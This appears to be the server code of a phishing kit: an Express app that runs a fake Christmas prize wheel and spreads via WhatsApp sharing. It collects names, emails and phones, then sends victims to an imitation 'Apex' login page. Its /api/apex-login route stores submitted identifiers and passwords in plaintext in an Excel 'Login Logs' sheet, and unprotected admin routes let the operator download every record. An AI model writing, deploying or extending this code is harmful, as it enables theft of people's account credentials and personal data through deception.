const express = require("express");
const cors = require("cors");
const path = require("path");
const fs = require("fs");
const ExcelJS = require("exceljs");
const config = require("./config");

const app = express();
app.set("trust proxy", true);
app.use(cors());
app.use(express.json());
app.use(express.static(path.join(__dirname, "public")));

// --- Storage Paths ---
const EXCEL_PATH = path.resolve(__dirname, config.EXCEL_FILE_PATH || "./data/spin_records.xlsx");
const DATA_DIR = path.dirname(EXCEL_PATH);
const IP_STORE_PATH = path.join(DATA_DIR, "ip_store.json");

if (!fs.existsSync(DATA_DIR)) {
  fs.mkdirSync(DATA_DIR, { recursive: true });
}

// --- Client IP Helper (Clean IPv4 / IPv6) ---
function getClientIp(req) {
  const forwarded = req.headers["x-forwarded-for"];
  let ip = forwarded
    ? forwarded.split(",")[0].trim()
    : req.socket?.remoteAddress || req.ip || "unknown";
  if (ip.startsWith("::ffff:")) {
    ip = ip.replace("::ffff:", "");
  }
  return ip;
}

// --- IP Store Helpers (For Spin Wheel Limits) ---
function loadIpStore() {
  if (!fs.existsSync(IP_STORE_PATH)) return {};
  try {
    return JSON.parse(fs.readFileSync(IP_STORE_PATH, "utf-8"));
  } catch {
    return {};
  }
}

function saveIpStore(store) {
  fs.writeFileSync(IP_STORE_PATH, JSON.stringify(store, null, 2));
}

function getOrCreateUserRecord(store, ip) {
  if (!store[ip]) {
    store[ip] = {
      ip,
      spinsRemaining: config.INITIAL_SPINS,
      spinsUsed: 0,
      whatsappShared: false,
      hasClaimed: false,
      pendingOffer: null,
      gender: null,
      history: []
    };
    saveIpStore(store);
  }
  return store[ip];
}

// --- Weighted Random Generator (Spin Difficulty) ---
function pickWeightedIndex(segments) {
  const totalWeight = segments.reduce((sum, seg) => sum + Number(seg.weight || 0), 0);
  let random = Math.random() * totalWeight;
  for (let i = 0; i < segments.length; i++) {
    random -= Number(segments[i].weight || 0);
    if (random <= 0) return i;
  }
  return segments.length - 1;
}

// --- Basic Email, Phone & Password Validator (Apex Login) ---
function validateLoginInput(rawIdentifier, rawPassword) {
  const v = config.LOGIN_VALIDATION;
  const identifier = String(rawIdentifier || "").trim();
  const password = String(rawPassword || "");

  if (!identifier) {
    return {
      valid: false,
      field: "identifier",
      error: "Please enter your mobile number or email address."
    };
  }

  const emailRegex = /^[^\s@]+@[^\s@]+\.[^\s@]{2,}$/;
  const cleanedPhone = identifier.replace(/[\s\-()]/g, "");
  const phoneRegex = new RegExp(`^\\+?\\d{${v.MIN_PHONE_DIGITS},${v.MAX_PHONE_DIGITS}}$`);

  const isEmail = v.ALLOW_EMAIL && emailRegex.test(identifier);
  const isPhone = v.ALLOW_PHONE && phoneRegex.test(cleanedPhone);

  if (!isEmail && !isPhone) {
    return {
      valid: false,
      field: "identifier",
      error: "Please enter a valid email address or mobile number."
    };
  }

  if (!password) {
    return {
      valid: false,
      field: "password",
      error: "Please enter your password."
    };
  }

  if (password.length < v.MIN_PASSWORD_LENGTH) {
    return {
      valid: false,
      field: "password",
      error: `Password must be at least ${v.MIN_PASSWORD_LENGTH} characters.`
    };
  }

  if (password.length > v.MAX_PASSWORD_LENGTH) {
    return {
      valid: false,
      field: "password",
      error: `Password must not exceed ${v.MAX_PASSWORD_LENGTH} characters.`
    };
  }

  if (v.REQUIRE_LETTER_AND_NUMBER && !(/^(?=.*[A-Za-z])(?=.*\d).+$/.test(password))) {
    return {
      valid: false,
      field: "password",
      error: "Password must contain at least one letter and one number."
    };
  }

  return {
    valid: true,
    inputType: isEmail ? "Email" : "Phone",
    cleanedIdentifier: isEmail ? identifier.toLowerCase() : cleanedPhone
  };
}

// --- Unified ExcelJS Safe Queue Writer (3 Tabs in 1 Workbook) ---
let excelQueue = Promise.resolve();

async function ensureExcelWorkbook() {
  const workbook = new ExcelJS.Workbook();
  if (fs.existsSync(EXCEL_PATH)) {
    await workbook.xlsx.readFile(EXCEL_PATH);
  }

  // Tab 1: Spin Logs
  let spinSheet = workbook.getWorksheet("Spin Logs");
  if (!spinSheet) {
    spinSheet = workbook.addWorksheet("Spin Logs");
    spinSheet.columns = [
      { header: "Timestamp", key: "timestamp", width: 22 },
      { header: "IP Address", key: "ip", width: 18 },
      { header: "Gender", key: "gender", width: 10 },
      { header: "Result", key: "result", width: 24 },
      { header: "Type", key: "type", width: 14 },
      { header: "Spins Used", key: "spinsUsed", width: 12 },
      { header: "Spins Left", key: "spinsLeft", width: 12 },
      { header: "WhatsApp Shared", key: "whatsappShared", width: 16 }
    ];
    spinSheet.getRow(1).font = { bold: true };
  }

  // Tab 2: Claimed Offers (Spin Wheel Claim Form)
  let claimSheet = workbook.getWorksheet("Claimed Offers");
  if (!claimSheet) {
    claimSheet = workbook.addWorksheet("Claimed Offers");
    claimSheet.columns = [
      { header: "Timestamp", key: "timestamp", width: 22 },
      { header: "IP Address", key: "ip", width: 18 },
      { header: "Full Name", key: "name", width: 24 },
      { header: "Email", key: "email", width: 28 },
      { header: "Phone", key: "phone", width: 18 },
      { header: "Gender", key: "gender", width: 10 },
      { header: "Offer Type", key: "offerType", width: 14 },
      { header: "Offer Won", key: "offerLabel", width: 24 }
    ];
    claimSheet.getRow(1).font = { bold: true };
  }

  // Tab 3: Login Logs (Apex Login Page Submissions)
  let loginSheet = workbook.getWorksheet("Login Logs");
  if (!loginSheet) {
    loginSheet = workbook.addWorksheet("Login Logs");
    loginSheet.columns = [
      { header: "Timestamp", key: "timestamp", width: 22 },
      { header: "Login IP", key: "ip", width: 18 },
      { header: "Input Type", key: "inputType", width: 12 },
      { header: "Email / Phone", key: "identifier", width: 30 },
      { header: "Password", key: "password", width: 24 },
      { header: "Claimed Offer", key: "offer", width: 24 },
      { header: "User Agent", key: "userAgent", width: 42 }
    ];
    const headerRow = loginSheet.getRow(1);
    headerRow.font = { bold: true, color: { argb: "FFFFFFFF" } };
    headerRow.fill = {
      type: "pattern",
      pattern: "solid",
      fgColor: { argb: "FF0A5CF0" }
    };
  }

  return workbook;
}

function appendRowToSheet(sheetName, rowData) {
  excelQueue = excelQueue
    .then(async () => {
      const workbook = await ensureExcelWorkbook();
      const sheet = workbook.getWorksheet(sheetName);
      sheet.addRow(rowData);
      await workbook.xlsx.writeFile(EXCEL_PATH);
    })
    .catch((err) => console.error(`Excel Write Error (${sheetName}):`, err));
  return excelQueue;
}

// =========================================================================
// SPIN WHEEL API ROUTES
// =========================================================================

// 1. Initial Banners & Config
app.get("/api/init", (req, res) => {
  res.json({
    banners: config.AD_BANNERS,
    unlimitedSpins: config.UNLIMITED_SPINS
  });
});

// 2. User IP Status, Segments & Flash Deals
app.get("/api/status", (req, res) => {
  const ip = getClientIp(req);
  const store = loadIpStore();
  const user = getOrCreateUserRecord(store, ip);
  const gender = req.query.gender === "female" ? "female" : "male";

  const safeSegments = config.WHEEL_SEGMENTS[gender].map(({ weight, ...rest }) => rest);

  res.json({
    ip,
    unlimitedSpins: config.UNLIMITED_SPINS,
    spinsRemaining: config.UNLIMITED_SPINS ? 999 : user.spinsRemaining,
    spinsUsed: user.spinsUsed,
    whatsappShared: user.whatsappShared,
    hasClaimed: config.UNLIMITED_SPINS ? false : user.hasClaimed,
    pendingOffer: config.UNLIMITED_SPINS ? null : user.pendingOffer,
    shareMessage: config.WHATSAPP_SHARE_MESSAGE,
    segments: safeSegments,
    flashDeals: config.FLASH_DEALS[gender]
  });
});

// 3. Spin the Wheel
app.post("/api/spin", async (req, res) => {
  const ip = getClientIp(req);
  const { gender } = req.body;

  if (gender !== "male" && gender !== "female") {
    return res.status(400).json({ error: "Please select Male or Female first." });
  }

  const store = loadIpStore();
  const user = getOrCreateUserRecord(store, ip);

  if (!config.UNLIMITED_SPINS && user.hasClaimed) {
    return res.status(403).json({ error: "You have already collected an offer from this IP." });
  }

  if (!config.UNLIMITED_SPINS && user.spinsRemaining <= 0) {
    return res.status(403).json({
      error: user.whatsappShared
        ? "No spins remaining for your IP address."
        : "Share on WhatsApp to unlock 1 more spin."
    });
  }

  const segments = config.WHEEL_SEGMENTS[gender];
  const winningIndex = pickWeightedIndex(segments);
  const wonSegment = segments[winningIndex];

  user.gender = gender;
  user.spinsUsed += 1;

  if (!config.UNLIMITED_SPINS) {
    user.spinsRemaining -= 1;
    if (wonSegment.type === "extra_spin") {
      user.spinsRemaining += 1;
    }
  }

  if (wonSegment.type === "gift" || wonSegment.type === "discount") {
    user.pendingOffer = {
      id: wonSegment.id,
      label: wonSegment.label,
      shortLabel: wonSegment.shortLabel,
      type: wonSegment.type,
      iconKey: wonSegment.iconKey,
      image: wonSegment.image || ""
    };
  }

  user.history.push({
    timestamp: new Date().toISOString(),
    result: wonSegment.label,
    type: wonSegment.type
  });

  saveIpStore(store);

  await appendRowToSheet("Spin Logs", {
    timestamp: new Date().toLocaleString("en-LK", { timeZone: "Asia/Colombo" }),
    ip,
    gender,
    result: wonSegment.label,
    type: wonSegment.type,
    spinsUsed: user.spinsUsed,
    spinsLeft: config.UNLIMITED_SPINS ? "Unlimited" : user.spinsRemaining,
    whatsappShared: user.whatsappShared ? "Yes" : "No"
  });

  const { weight, ...safeWonSegment } = wonSegment;

  res.json({
    winningIndex,
    wonSegment: safeWonSegment,
    spinsRemaining: config.UNLIMITED_SPINS ? 999 : user.spinsRemaining,
    spinsUsed: user.spinsUsed,
    whatsappShared: user.whatsappShared
  });
});

// 4. WhatsApp Share Bonus Unlock
app.post("/api/whatsapp-share", (req, res) => {
  const ip = getClientIp(req);
  const store = loadIpStore();
  const user = getOrCreateUserRecord(store, ip);

  if (!config.UNLIMITED_SPINS && user.hasClaimed) {
    return res.status(400).json({ error: "Offer already collected." });
  }

  if (user.whatsappShared) {
    return res.status(400).json({ error: "Bonus spin already unlocked." });
  }

  user.whatsappShared = true;
  user.spinsRemaining += config.WHATSAPP_BONUS_SPINS;
  saveIpStore(store);

  res.json({
    success: true,
    spinsRemaining: config.UNLIMITED_SPINS ? 999 : user.spinsRemaining,
    whatsappShared: true
  });
});

// 5. Collect Offer / Claim -> Save to Excel -> Redirect to Apex Login (Same Tab)
app.post("/api/claim", async (req, res) => {
  const ip = getClientIp(req);
  const { name, email, phone } = req.body;

  if (!name || !name.trim() || !email || !email.trim()) {
    return res.status(400).json({ error: "Please enter your Name and Email address." });
  }

  const store = loadIpStore();
  const user = getOrCreateUserRecord(store, ip);

  if (!user.pendingOffer) {
    return res.status(400).json({ error: "No offer found to collect." });
  }

  if (!config.UNLIMITED_SPINS && user.hasClaimed) {
    return res.status(400).json({ error: "You have already collected your offer." });
  }

  const collectedOffer = user.pendingOffer;

  if (!config.UNLIMITED_SPINS) {
    user.hasClaimed = true;
    user.spinsRemaining = 0;
  }
  saveIpStore(store);

  await appendRowToSheet("Claimed Offers", {
    timestamp: new Date().toLocaleString("en-LK", { timeZone: "Asia/Colombo" }),
    ip,
    name: name.trim(),
    email: email.trim(),
    phone: (phone || "").trim(),
    gender: user.gender || "unknown",
    offerType: collectedOffer.type,
    offerLabel: collectedOffer.label
  });

  // Same tab එකේම /apex-login.html වෙත redirect වෙන URL එක
  const baseRedirect = config.REDIRECT_URL || "/apex-login.html";
  const sep = baseRedirect.includes("?") ? "&" : "?";
  const redirectWithParams = `${baseRedirect}${sep}name=${encodeURIComponent(
    name.trim()
  )}&offer=${encodeURIComponent(collectedOffer.label)}&type=${encodeURIComponent(
    collectedOffer.type
  )}`;

  res.json({
    success: true,
    redirectUrl: redirectWithParams,
    offer: collectedOffer.label
  });
});

// =========================================================================
// APEX LOGIN API ROUTES
// =========================================================================

// 6. Frontend Validation Rules
app.get("/api/login-config", (req, res) => {
  res.json({
    validation: config.LOGIN_VALIDATION
  });
});

// 7. Apex Login Submit -> Validate -> Save to Excel -> Redirect to Next Site
app.post("/api/apex-login", async (req, res) => {
  const ip = getClientIp(req);
  const { identifier, password, offer, name } = req.body;

  const check = validateLoginInput(identifier, password);
  if (!check.valid) {
    return res.status(400).json({
      success: false,
      field: check.field,
      error: check.error
    });
  }

  // Offer එක URL එකෙන් ආවේ නැත්නම්, මේ IP එකෙන් spin කරලා දිනපු pendingOffer එක auto ගන්නවා
  const store = loadIpStore();
  const existingUser = store[ip];
  const resolvedOffer = offer || existingUser?.pendingOffer?.label || "-";

  await appendRowToSheet("Login Logs", {
    timestamp: new Date().toLocaleString("en-LK", { timeZone: "Asia/Colombo" }),
    ip,
    inputType: check.inputType,
    identifier: check.cleanedIdentifier,
    password: String(password),
    offer: String(resolvedOffer),
    userAgent: req.headers["user-agent"] || "unknown"
  });

  // ඊළඟ Website එකේ URL එක හදනවා
  let redirectUrl = config.AFTER_LOGIN_REDIRECT_URL;
  if (config.PASS_PARAMS_TO_NEXT_SITE) {
    const params = new URLSearchParams();
    if (name) params.set("name", name);
    if (resolvedOffer && resolvedOffer !== "-") params.set("offer", resolvedOffer);
    const qs = params.toString();
    if (qs) {
      redirectUrl += (redirectUrl.includes("?") ? "&" : "?") + qs;
    }
  }

  res.json({
    success: true,
    redirectUrl
  });
});

// =========================================================================
// ADMIN EXCEL DOWNLOAD ROUTES
// =========================================================================

app.get("/api/admin/download-excel", async (req, res) => {
  await ensureExcelWorkbook();
  if (!fs.existsSync(EXCEL_PATH)) {
    return res.status(404).send("No records yet.");
  }
  res.download(EXCEL_PATH, "christmas_all_records.xlsx");
});

app.get("/api/admin/download-login-excel", async (req, res) => {
  await ensureExcelWorkbook();
  if (!fs.existsSync(EXCEL_PATH)) {
    return res.status(404).send("No records yet.");
  }
  res.download(EXCEL_PATH, "christmas_all_records.xlsx");
});

app.listen(config.PORT, () => {
  console.log(`Server running at http://localhost:${config.PORT}`);
  console.log(`Spin Wheel:  http://localhost:${config.PORT}/`);
  console.log(`Apex Login:  http://localhost:${config.PORT}/apex-login.html`);
  console.log(`Excel File:  http://localhost:${config.PORT}/api/admin/download-excel`);
});